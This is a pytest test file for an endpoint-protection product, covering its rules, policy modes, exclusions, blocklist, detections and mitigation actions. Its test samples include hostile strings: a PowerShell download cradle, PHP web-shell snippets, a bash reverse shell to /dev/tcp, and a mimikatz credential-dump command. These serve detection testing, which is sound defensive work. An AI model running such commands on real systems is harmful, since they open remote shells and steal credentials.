"""v9.20.0 - endpoint protection: rules, policies (off / audit / protect), what an agent receives, detections,
Mitigate, exclusions, blocklist, machines.

    cd src && WAF_IT_DB=1 python -m pytest tests/test_epp9200.py -q
"""
import asyncio
import json
import os
import subprocess
import sys
import time
import uuid
from datetime import datetime, timezone
from types import SimpleNamespace

import pytest

SRC = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, SRC)
DB = os.getenv("WAF_IT_DB") == "1"
UTC = timezone.utc

from core.settings import settings  # noqa: E402
from epp import rules as R  # noqa: E402
from epp import service as S  # noqa: E402


def _tok(role="super_admin", email="soc@v9200.test"):
    import jwt
    return {"Authorization": "Bearer " + jwt.encode({"sub": email, "id": 1, "email": email, "role": role, "type": "access",
                                                      "exp": int(time.time()) + 900}, settings.jwt_secret_key, algorithm=settings.jwt_algorithm)}


# ── pure ─────────────────────────────────────────────────────────────────────
def test_pattern_rules_are_validated_in_words():
    ok = R.parse_pattern('{"strings": [{"text": "DownloadString"}, {"hex": "4D 5A 90"}, {"regex": "evil[0-9]+"}], "condition": 2, "nocase": true, "extensions": [".PS1"]}')
    assert ok == {"strings": [{"text": "DownloadString"}, {"hex": "4d5a90"}, {"regex": "evil[0-9]+"}], "condition": 2, "nocase": True, "extensions": [".ps1"]}
    for body, word in (("{not json", "not valid JSON"), ('{"strings": []}', "at least one"), ('{"strings": [{"text": "ab"}]}', "fewer than 3"),
                       ('{"strings": [{"hex": "zz"}]}', "hex digits"), ('{"strings": [{"regex": "("}]}', "regular expression"),
                       ('{"strings": [{"text": "abc", "hex": "4d5a90"}]}', "exactly one"), ('{"strings": [{"text": "abc"}], "condition": 5}', "outside 1..1"),
                       ('{"strings": [{"text": "abc"}], "extensions": ["ps1"]}', "extensions")):
        with pytest.raises(R.RuleError, match=word):
            R.parse_pattern(body)
    for b in R.BUILTIN:
        R.parse_pattern(b["body"])
    with pytest.raises(R.RuleError):
        R.validate("sigma", "x")
    with pytest.raises(R.RuleError, match="rule Name"):
        R.validate("yara", "this is not yara")


def test_rule_test_on_a_sample_and_yara_split():
    cradle = json.dumps(next(b for b in R.BUILTIN if b["name"] == "PowerShell download cradle")["body"])
    t = R.test_rule("pattern", cradle, b"IEX (New-Object Net.WebClient).DownloadString('http://x')", "a.ps1")
    assert t["valid"] and t["matched"] and t["strings_found"] == 3
    t = R.test_rule("pattern", cradle, b"IEX (New-Object Net.WebClient).DownloadString('http://x')", "a.txt")
    assert not t["matched"] and "limited to" in t["note"]
    assert not R.test_rule("pattern", cradle, b"Write-Host hello", "a.ps1")["matched"]
    webshell = json.dumps(next(b for b in R.BUILTIN if b["name"].startswith("Web shell"))["body"])
    assert R.test_rule("pattern", webshell, b"<?php eval($_POST['c']); ?>", "x.php")["matched"]
    assert not R.test_rule("pattern", webshell, b"<?php echo htmlspecialchars($_POST['c']); ?>", "x.php")["matched"]
    parts = R.split_yara('import "pe"\nrule A { strings: $a = "x{y}" condition: $a }\n// c\nprivate rule B\n{\n  condition: true\n}\n')
    assert [p["name"] for p in parts] == ["A", "B"] and parts[0]["body"].startswith('import "pe"') and parts[1]["body"].endswith("}")
    assert R.split_yara("nothing here") == []


def test_the_agent_and_the_server_match_patterns_the_same_way():
    """The agent has its own copy of the matcher; both must give the same answers."""
    cases = []
    for b in R.BUILTIN:
        for sample, name in ((b"IEX (New-Object Net.WebClient).DownloadString('h')", "a.ps1"), (b"<?php system($_GET['x']);", "s.php"), (b"plain text", "n.txt"),
                             (b"X5O!P%@AP EICAR-STANDARD-ANTIVIRUS-TEST-FILE!", "e.com"), (b"bash -i >& /dev/tcp/1.2.3.4/9 0>&1", "r.sh"),
                             (b"mimikatz sekurlsa::logonpasswords", "m.txt"), (b"AutoOpen WScript.Shell powershell", "b.docm")):
            cases.append({"body": R.parse_pattern(b["body"]), "sample": sample.decode(), "name": name})
    server = [R.match_pattern(c["body"], c["sample"].encode(), os.path.splitext(c["name"])[1])[0] for c in cases]
    code = ("import json,sys,os\nsys.path.insert(0, sys.argv[1])\nfrom collectors.endpoint_protection import PatternRule\n"
            "out=[]\nfor c in json.load(sys.stdin):\n    d=c['sample'].encode(); out.append(PatternRule({'id':1,'name':'x','body':c['body']}).match(d, d.lower(), os.path.splitext(c['name'])[1]))\nprint(json.dumps(out))")
    p = subprocess.run([sys.executable, "-c", code, os.path.join(os.path.dirname(SRC), "agent")], input=json.dumps(cases), capture_output=True, text=True, timeout=60)
    assert p.returncode == 0, p.stderr[-800:]
    assert json.loads(p.stdout.strip().splitlines()[-1]) == server
    assert any(server) and not all(server)


def test_what_an_agent_receives_per_mode():
    settings_ = R.clean_settings({"scan": {"action": "quarantine"}, "ransomware": {"action": "kill_isolate", "canaries": True}})
    shared = {"rules": [{"id": 1, "name": "r", "kind": "pattern", "severity": 4, "body": "{}"}], "hashes": [{"sha256": "a" * 64, "name": "x"}]}
    excl = {"paths": ["/opt/db/"], "hashes": ["b" * 64], "processes": ["rsync"]}
    pol = lambda mode: SimpleNamespace(id=3, name="Servers", mode=mode, settings=settings_)   # noqa: E731
    protect, audit, off = (S.compile_policy(pol(m), shared, excl) for m in ("protect", "audit", "off"))
    assert protect["scan"]["action"] == "quarantine" and protect["ransomware"]["action"] == "kill_isolate" and protect["ransomware"]["canaries"]
    assert protect["scan"]["exclude_paths"] == ["/opt/db/"] and protect["ransomware"]["exclude_processes"] == ["rsync"]
    # audit: everything is still watched, nothing is ever done
    assert audit["scan"]["enabled"] and audit["scan"]["action"] == "detect" and audit["ransomware"]["action"] == "detect" and audit["rules"]
    # off: nothing is scanned, no rules or hashes are even sent, no guard files
    assert not off["scan"]["enabled"] and not off["ransomware"]["enabled"] and not off["heuristic"]["enabled"] and not off["ransomware"]["canaries"]
    assert off["rules"] == [] and off["hashes"] == []
    assert len({protect["version"], audit["version"], off["version"]}) == 3            # any change is a new version for the agent
    assert S.compile_policy(pol("protect"), shared, excl)["version"] == protect["version"]
    for bad in ({"scan": {"action": "delete"}}, {"ransomware": {"action": "format"}}, {"ransomware": {"files": 1}}, {"scan": {"max_mb": "x"}}):
        with pytest.raises(R.RuleError):
            R.clean_settings(bad)


# ── with the database ────────────────────────────────────────────────────────
@pytest.mark.skipif(not DB, reason="needs PostgreSQL (WAF_IT_DB=1)")
def test_policies_detections_mitigate_end_to_end():
    import httpx
    from unittest.mock import patch
    sent, replies = [], {}

    async def fake_mqtt(agent_name, command, args=None, timeout=None):
        sent.append((agent_name, command, args))
        r = replies.get(command)
        return r(agent_name, args) if callable(r) else r

    async def go():
        from main import app
        from db.db import create_db_and_tables, get_async_session, push_data_to_db as on_message
        from sqlalchemy import delete, select
        from models.agent_model import AgentGroups, Agents
        from models.audit_log_model import AuditLogs
        from models.edr_model import IsolationState, QuarantinedFiles
        from models.epp_model import EppAgentState, EppDetections, EppExclusions, EppHashes, EppPolicies, EppPolicyVersions, EppRules
        from models.response_model import ResponseActions
        from models.security_alert_model import SecurityAlerts
        await create_db_and_tables()
        tag = uuid.uuid4().hex[:6]
        srv, pc = f"srv-{tag}", f"pc-{tag}"
        import hashlib
        HA, HC, HD = (hashlib.sha256((x + tag).encode()).hexdigest() for x in "acd")
        A, V = _tok(), _tok(role="view_only", email="viewer@v9200.test")
        c = httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://t/api/v1")
        made = {"pol": [], "rule": [], "hash": [], "excl": []}

        async def wipe():
            async with get_async_session() as db:
                for m, col in ((EppDetections, EppDetections.agent_name), (EppAgentState, EppAgentState.agent_name), (ResponseActions, ResponseActions.agent_name),
                               (IsolationState, IsolationState.agent_name), (QuarantinedFiles, QuarantinedFiles.agent_name), (SecurityAlerts, SecurityAlerts.agent_name),
                               (Agents, Agents.agent_name)):
                    await db.execute(delete(m).where(col.in_([srv, pc])))
                await db.execute(delete(EppExclusions).where(EppExclusions.id.in_(made["excl"] or [0])))
                await db.execute(delete(EppHashes).where(EppHashes.id.in_(made["hash"] or [0])))
                await db.execute(delete(EppRules).where(EppRules.id.in_(made["rule"] or [0])))
                await db.execute(delete(EppPolicyVersions).where(EppPolicyVersions.policy_id.in_(made["pol"] or [0])))
                await db.execute(delete(EppPolicies).where(EppPolicies.id.in_(made["pol"] or [0])))
                await db.execute(delete(AgentGroups).where(AgentGroups.group_name == f"servers-{tag}"))
                d = (await db.execute(select(EppPolicies).where(EppPolicies.is_default.is_(True)))).scalars().first()
                if d is not None:
                    d.mode = "off"
                await db.commit()
        try:
            with patch("utils.mqtt_utils.mqtt_request", fake_mqtt):
                async with get_async_session() as db:
                    g = AgentGroups(group_name=f"servers-{tag}")
                    db.add(g)
                    await db.flush()
                    gid = g.id
                    db.add_all([Agents(agent_name=srv, host_name=srv, os="Linux", agent_version="9.20.0", is_active=True, status="active", group_id=gid),
                                Agents(agent_name=pc, host_name=pc, os="Windows", agent_version="9.20.0", is_active=True, status="active")])
                    await db.commit()

                # ─── upgrade state: a Default policy that is OFF, and the starter rules ───
                d = (await c.get("/epp/policies", headers=A)).json()["data"]
                default = next(p for p in d["policies"] if p["is_default"])
                assert default["mode"] == "off" and d["can_edit"] and any(x["id"] == gid for x in d["groups"])
                rl = (await c.get("/epp/rules", headers=A)).json()["data"]["rules"]
                assert {r["name"] for r in rl} >= {b["name"] for b in R.BUILTIN} and all(r["builtin"] for r in rl if r["source"] == "Built-in")
                async with get_async_session() as db:
                    off = await S.effective_policy(db, pc)
                    assert off["mode"] == "off" and not off["scan"]["enabled"] and off["rules"] == []
                    # an agent that starts while everything is off is not bothered
                    n = len(sent)
                await S.handle_request(pc, {"version": 0})
                assert len(sent) == n

                # ─── a policy for the server group, in Audit mode ───
                replies["epp_policy"] = lambda a, args: {"result": {"success": True, "version": args["version"], "yara_available": True, "pattern_rules": len(args["rules"]),
                                                                    "yara_rules": 0, "hashes": len(args["hashes"]), "rule_errors": [], "canaries": [], "stats": {"scanned": 12}}}
                body = {"name": f"Servers {tag}", "mode": "audit", "group_ids": [gid], "settings": {"scan": {"action": "quarantine"}, "ransomware": {"action": "kill_isolate"}}}
                r = await c.post("/epp/policies", headers=A, json=body)
                assert r.status_code == 201, r.text
                pid = r.json()["data"]["id"]
                made["pol"].append(pid)
                assert (await c.post("/epp/policies", headers=A, json=body)).status_code == 409                       # same name
                assert (await c.post("/epp/policies", headers=A, json={**body, "name": "other " + tag})).status_code == 409    # the group has a policy
                assert (await c.post("/epp/policies", headers=A, json={**body, "name": "x" + tag, "group_ids": [], "mode": "destroy"})).status_code == 400
                assert (await c.post("/epp/policies", headers=A, json={**body, "name": "y" + tag, "group_ids": [], "settings": {"scan": {"action": "wipe"}}})).status_code == 400
                assert (await c.post("/epp/policies", headers=V, json={**body, "name": "z" + tag, "group_ids": []})).status_code == 403
                async with get_async_session() as db:
                    eff = await S.effective_policy(db, srv)
                    assert eff["policy_id"] == pid and eff["mode"] == "audit" and eff["scan"]["action"] == "detect" and eff["ransomware"]["action"] == "detect"
                    assert len(eff["rules"]) >= len(R.BUILTIN)
                    assert (await S.effective_policy(db, pc))["mode"] == "off"                                         # the other machine keeps Default
                    r = await S.push(db, srv, fake_mqtt)
                    assert r["delivered"]
                ms = {m["agent_name"]: m for m in (await c.get("/epp/machines", headers=A)).json()["data"]["machines"]}
                assert ms[srv]["state"] == "audit" and ms[srv]["policy_name"] == f"Servers {tag}" and ms[srv]["scanned"] == 12 and ms[pc]["state"] == "off"

                # ─── switching to Protect is a new version with a history line; the agent gets the real actions ───
                r = await c.put(f"/epp/policies/{pid}", headers=A, json={**body, "mode": "protect"})
                assert r.status_code == 200 and r.json()["data"]["version"] == 2 and r.json()["data"]["mode"] == "protect"
                assert (await c.put(f"/epp/policies/{pid}", headers=A, json={**body, "mode": "protect"})).json()["message"] == "Nothing changed"
                vs = (await c.get(f"/epp/policies/{pid}/versions", headers=A)).json()["data"]["versions"]
                assert [v["version"] for v in vs] == [2, 1] and "mode audit -> protect" in vs[0]["summary"]
                async with get_async_session() as db:
                    eff = await S.effective_policy(db, srv)
                    assert eff["scan"]["action"] == "quarantine" and eff["ransomware"]["action"] == "kill_isolate"
                ms = {m["agent_name"]: m for m in (await c.get("/epp/machines", headers=A)).json()["data"]["machines"]}
                assert ms[srv]["state"] in ("out_of_date", "protect")                    # until the background push has been answered
                r = await c.post(f"/epp/machines/{srv}/push", headers=A)
                assert r.json()["data"]["delivered"]
                ms = {m["agent_name"]: m for m in (await c.get("/epp/machines", headers=A)).json()["data"]["machines"]}
                assert ms[srv]["state"] == "protect"
                # an agent older than 9.20 answers nothing useful: said plainly, state stays not reported
                replies["epp_policy"] = None
                r = await c.post(f"/epp/machines/{srv}/push", headers=A)
                assert not r.json()["data"]["delivered"] and "did not answer" in r.json()["message"]
                # put version 1 back
                r = await c.post(f"/epp/policies/{pid}/versions/1/restore", headers=A)
                assert r.json()["data"]["mode"] == "audit" and r.json()["data"]["version"] == 3
                assert (await c.post(f"/epp/policies/{pid}/versions/99/restore", headers=A)).status_code == 404

                # ─── rules: checked before they are saved ───
                r = await c.post("/epp/rules", headers=A, json={"name": "bad", "kind": "pattern", "body": '{"strings": [{"text": "ab"}]}'})
                assert r.status_code == 400 and "fewer than 3" in r.json()["detail"]
                r = await c.post("/epp/rules", headers=A, json={"name": f"Marker {tag}", "kind": "pattern", "severity": 5, "body": '{"strings": [{"text": "radis-marker-' + tag + '"}]}'})
                assert r.status_code == 201
                rid = r.json()["data"]["id"]
                made["rule"].append(rid)
                t = (await c.post("/epp/rules/test", headers=A, json={"kind": "pattern", "body": '{"strings": [{"text": "hello world"}]}', "sample": "say Hello World"})).json()["data"]
                assert t["valid"] and t["matched"] is False                              # case matters unless nocase
                t = (await c.post("/epp/rules/test", headers=A, json={"kind": "pattern", "body": "{", "sample": "x"})).json()["data"]
                assert t["valid"] is False and "JSON" in t["error"]
                builtin = next(x for x in rl if x["builtin"])
                r = await c.put(f"/epp/rules/{builtin['id']}", headers=A, json={"name": "renamed", "kind": "pattern", "severity": 2, "body": "{}", "enabled": False})
                assert r.status_code == 200 and r.json()["data"]["name"] == builtin["name"] and not r.json()["data"]["enabled"]       # text of a built-in rule is kept
                assert (await c.delete(f"/epp/rules/{builtin['id']}", headers=A)).status_code == 400
                await c.put(f"/epp/rules/{builtin['id']}", headers=A, json={"name": "x", "kind": "pattern", "severity": builtin["severity"], "body": "{}", "enabled": True})
                yar = 'rule Y_' + tag + ' { strings: $a = "abc" condition: $a }\nrule Broken_' + tag + ' { condition: undefined_thing }'
                r = (await c.post("/epp/rules/import-yara", headers=A, json={"text": yar, "file_name": "soc.yar"})).json()["data"]
                assert "Y_" + tag in r["valid"] and r["added"] == 0                      # dry run by default
                if R.YARA_AVAILABLE:
                    assert [e["name"] for e in r["errors"]] == ["Broken_" + tag]
                r = (await c.post("/epp/rules/import-yara", headers=A, json={"text": yar, "file_name": "soc.yar", "dry_run": False})).json()["data"]
                async with get_async_session() as db:
                    imp = (await db.execute(select(EppRules).where(EppRules.name.in_(["Y_" + tag, "Broken_" + tag])))).scalars().all()
                    made["rule"] += [x.id for x in imp]
                    assert all(not x.enabled and x.source == "Imported: soc.yar" for x in imp) and len(imp) == r["added"]     # imported switched off

                # ─── exclusions: open folders are refused ───
                for bad in ("/tmp", "/tmp/", "C:\\Users\\Public\\Downloads\\", "/home/", "C:\\", "relative/path"):
                    r = await c.post("/epp/exclusions", headers=A, json={"kind": "path", "value": bad, "reason": "because"})
                    assert r.status_code == 400, bad
                assert (await c.post("/epp/exclusions", headers=A, json={"kind": "path", "value": "/opt/db/data", "reason": ""})).status_code == 422     # a reason is required
                r = await c.post("/epp/exclusions", headers=A, json={"kind": "path", "value": "/opt/db/data", "reason": "database files", "policy_id": pid})
                assert r.status_code == 201 and r.json()["data"]["value"] == "/opt/db/data/"
                made["excl"].append(r.json()["data"]["id"])
                r = await c.post("/epp/exclusions", headers=A, json={"kind": "process", "value": "RSYNC", "reason": "nightly sync", "expires_days": 30})
                made["excl"].append(r.json()["data"]["id"])
                assert (await c.post("/epp/exclusions", headers=A, json={"kind": "process", "value": "/usr/bin/rsync", "reason": "x y z"})).status_code == 400
                assert (await c.post("/epp/exclusions", headers=A, json={"kind": "hash", "value": "abc", "reason": "x y z"})).status_code == 400
                async with get_async_session() as db:
                    eff = await S.effective_policy(db, srv)
                    assert eff["scan"]["exclude_paths"] == ["/opt/db/data/"] and eff["ransomware"]["exclude_processes"] == ["rsync"]
                    assert (await S.effective_policy(db, pc))["scan"]["exclude_paths"] == []          # that exclusion belongs to the server policy only
                assert any(e["value"] == "rsync" and e["expires_at"] for e in (await c.get("/epp/exclusions", headers=A)).json()["data"]["exclusions"])

                # ─── blocklist ───
                r = await c.post("/epp/hashes", headers=A, json={"hashes": [HA.upper() + ",Bad tool", "not-a-hash", HA]})
                assert r.status_code == 201 and r.json()["data"] == {"added": 1, "existing": 1, "invalid": ["not-a-hash"]}
                hs = (await c.get("/epp/hashes", headers=A)).json()["data"]["hashes"]
                hrow = next(h for h in hs if h["sha256"] == HA)
                made["hash"].append(hrow["id"])
                assert hrow["name"] == "Bad tool"
                assert (await c.post("/epp/hashes", headers=A, json={"hashes": ["zz"]})).status_code == 400

                # ─── detections arrive from the agents exactly as the agent sends them ───
                now = datetime.now(UTC).isoformat()
                ev = lambda **k: {"category": "epp_detection", "timestamp": now, "policy_version": 1, "score": 100, **k}   # noqa: E731
                await on_message({"meta_data": {"agent_name": srv, "main_ip": "10.0.0.7"}, "event_data": [
                    ev(severity="critical", engine="ransomware", rule_id="RANSOM-MASS-RENAME", rule_name="31 files renamed to '.lock3d' in 30 s", action="killed",
                       file_path="/home/app/q3.xlsx.lock3d", file_name="q3.xlsx.lock3d", process_name="python3 (pid 20475)", isolated=False, detail="evidence"),
                    ev(severity="high", engine="pattern", rule_id=f"RULE-{rid}", rule_name=f"Marker {tag}", action="detected", file_path="/tmp/dropper.sh",
                       file_name="dropper.sh", file_sha256=HC, detail="pattern rule matched"),
                    ev(severity="medium", engine="heuristic", rule_id="HEURISTIC-STATIC", rule_name="Static heuristics", action="detected", score=85,
                       file_path="/tmp/slip.pdf.exe", file_name="slip.pdf.exe", file_sha256=HD, detail="double extension (.pdf.exe)")]})
                dl = (await c.get("/epp/detections", headers=A, params={"agent": srv})).json()["data"]
                assert dl["count"] == 3 and {d["status"] for d in dl["detections"]} == {"new"}
                by = {d["engine"]: d for d in dl["detections"]}
                assert (await c.get("/epp/detections", headers=A, params={"agent": srv, "severity": "critical"})).json()["data"]["count"] == 1
                assert (await c.get("/epp/detections", headers=A, params={"q": "dropper", "agent": srv})).json()["data"]["count"] == 1
                assert (await c.get("/epp/detections", headers=A, params={"q": "%", "agent": srv})).json()["data"]["count"] == 0        # % is a character, not a wildcard
                assert (await c.get("/epp/detections", headers=A, params={"status": "weird"})).status_code == 400
                async with get_async_session() as db:
                    al = {a.rule_id: a for a in (await db.execute(select(SecurityAlerts).where(SecurityAlerts.agent_name == srv))).scalars().all()}
                    assert set(al) == {"EPP-RANSOMWARE", "EPP-MALWARE-FILE", "EPP-SUSPICIOUS-FILE"}                     # each is an alert in Events / SOC
                    assert al["EPP-RANSOMWARE"].severity == 5 and al["EPP-MALWARE-FILE"].category == "endpoint" and "process killed" in al["EPP-RANSOMWARE"].detail
                rl2 = {x["id"]: x for x in (await c.get("/epp/rules", headers=A)).json()["data"]["rules"]}
                assert rl2[rid]["hits"] == 1

                # ─── handling: take, note, false positive ───
                r = await c.patch("/epp/detections", headers=A, json={"ids": [by["heuristic"]["id"]], "owner": "me"})
                d0 = r.json()["data"]["detections"][0]
                assert d0["owner"] == "soc@v9200.test" and d0["status"] == "investigating"
                r = await c.patch("/epp/detections", headers=A, json={"ids": [by["heuristic"]["id"]], "status": "false_positive", "note": "known tool"})
                assert r.json()["data"]["detections"][0]["handled_by"] == "soc@v9200.test"
                assert (await c.patch("/epp/detections", headers=A, json={"ids": [by["heuristic"]["id"]], "status": "gone"})).status_code == 400
                assert (await c.patch("/epp/detections", headers=V, json={"ids": [by["heuristic"]["id"]], "status": "new"})).status_code == 403
                assert (await c.get("/epp/detections", headers=A, params={"agent": srv, "status": "open"})).json()["data"]["count"] == 2

                # ─── Mitigate: several actions, each with its own result ───
                replies["kill_process"] = {"result": {"success": True, "killed": [{"pid": 77, "name": "dropper.sh", "path": "/tmp/dropper.sh"}], "refused": [], "failed": []}}
                replies["quarantine_file"] = {"ok": True, "quarantine_id": "q_0123456789ab", "original_path": "/tmp/dropper.sh", "file_name": "dropper.sh", "sha256": HC}
                replies["isolate_host"] = {"isolated": True, "allowed": {"all": ["10.0.0.5"]}, "auto_release_at": None}
                n = len(sent)
                r = await c.post("/epp/mitigate", headers=A, json={"ids": [by["pattern"]["id"]], "actions": ["resolve", "isolate", "blocklist", "quarantine", "kill"],
                                                                   "reason": "confirmed dropper", "isolate_minutes": 60})
                assert r.status_code == 200, r.text
                res = r.json()["data"]["results"][0]
                assert [x["action"] for x in res["results"]] == ["kill", "quarantine", "blocklist", "isolate", "resolve"]       # always in the safe order
                assert all(x["ok"] for x in res["results"]) and r.json()["data"]["failed"] == 0
                assert res["detection"]["status"] == "resolved" and res["detection"]["action"] == "quarantined" and res["detection"]["isolated"]
                cmds = [(s[1], s[2]) for s in sent[n:] if s[0] == srv and s[1] != "epp_policy"]
                assert [x[0] for x in cmds] == ["kill_process", "quarantine_file", "isolate_host"]
                assert cmds[0][1]["path"] == "/tmp/dropper.sh" and cmds[1][1]["sha256"] == HC and cmds[2][1]["auto_release_minutes"] == 60
                async with get_async_session() as db:
                    h = (await db.execute(select(EppHashes).where(EppHashes.sha256 == HC))).scalars().first()
                    made["hash"].append(h.id)
                    assert h.source == "mitigate"
                    assert any(x["sha256"] == HC for x in (await S.effective_policy(db, pc))["hashes"]) is False       # pc's policy is off: it gets nothing
                    kinds = [a.kind for a in (await db.execute(select(ResponseActions).where(ResponseActions.agent_name == srv))).scalars().all()]
                    assert sorted(kinds) == ["isolate", "kill", "quarantine"]
                # an agent that does not answer: said per action, the rest still happens
                replies["kill_process"] = None
                replies["isolate_host"] = None
                r = await c.post("/epp/mitigate", headers=A, json={"ids": [by["ransomware"]["id"]], "actions": ["kill", "isolate", "resolve"]})
                rr = {x["action"]: x for x in r.json()["data"]["results"][0]["results"]}
                assert not rr["kill"]["ok"] and not rr["isolate"]["ok"] and "did not answer" in rr["isolate"]["text"] and rr["resolve"]["ok"]
                assert r.json()["data"]["failed"] == 2
                assert (await c.post("/epp/mitigate", headers=A, json={"ids": [by["ransomware"]["id"]], "actions": ["format_disk"]})).status_code == 400
                assert (await c.post("/epp/mitigate", headers=V, json={"ids": [by["ransomware"]["id"]], "actions": ["resolve"]})).status_code == 403
                assert (await c.post("/epp/mitigate", headers=A, json={"ids": [99999999], "actions": ["resolve"]})).status_code == 404
                one = (await c.get(f"/epp/detections/{by['pattern']['id']}", headers=A)).json()["data"]
                assert one["on_blocklist"] and one["seen_on"] == [{"agent_name": srv, "count": 1}] and {x["kind"] for x in one["responses"]} >= {"kill", "quarantine", "isolate"}

                # ─── overview: real counts ───
                ov = (await c.get("/epp/overview", headers=A, params={"days": 7})).json()["data"]
                assert ov["total"] >= 3 and ov["auto_handled"] >= 1 and len(ov["per_day"]) == 7 and ov["per_day"][-1]["critical"] >= 1
                assert {e["engine"] for e in ov["by_engine"]} >= {"ransomware", "pattern", "heuristic"} and ov["machines"] >= 2 and ov["coverage"].get("off", 0) >= 1
                ap = (await c.get(f"/epp/policies/{pid}/audit-preview", headers=A)).json()["data"]
                assert ap["machines"] == 1 and ap["would_have_acted"] == 0                # the pattern one was quarantined by Mitigate; heuristics never count

                # ─── scan now ───
                replies["epp_scan"] = {"result": {"ok": True, "files": 214, "detections": [{"file_path": "/tmp/x", "engine": "pattern"}], "truncated": False}}
                r = await c.post(f"/epp/machines/{srv}/scan", headers=A, json={"path": "/tmp"})
                assert r.json()["data"]["files"] == 214 and "214 file(s) checked, 1 detection(s)" in r.json()["message"]
                replies["epp_scan"] = None
                assert "did not answer" in (await c.post(f"/epp/machines/{srv}/scan", headers=A, json={"path": "/tmp"})).json()["message"]
                assert (await c.post("/epp/machines/nope/scan", headers=A, json={"path": "/tmp"})).status_code == 404

                # ─── delete the policy: its machine falls back to Default; Default cannot be deleted ───
                assert (await c.delete(f"/epp/policies/{default['id']}", headers=A)).status_code == 400
                assert (await c.delete(f"/epp/policies/{pid}", headers=A)).status_code == 200
                async with get_async_session() as db:
                    assert (await S.effective_policy(db, srv))["policy_id"] == default["id"]
                    acts = {a.action for a in (await db.execute(select(AuditLogs).where(AuditLogs.actor_email == "soc@v9200.test", AuditLogs.action.like("epp.%")))).scalars().all()}
                    assert {"epp.policy.create", "epp.policy.update", "epp.policy.restore", "epp.policy.delete", "epp.rule.create", "epp.rule.import", "epp.exclusion.add",
                            "epp.hash.add", "epp.detection.update", "epp.mitigate", "epp.scan"} <= acts
                await asyncio.sleep(0.3)                                                  # let background pushes finish before the wipe
        finally:
            await asyncio.gather(*list(S._tasks), return_exceptions=True)
            await wipe()
            await c.aclose()
    asyncio.run(go())
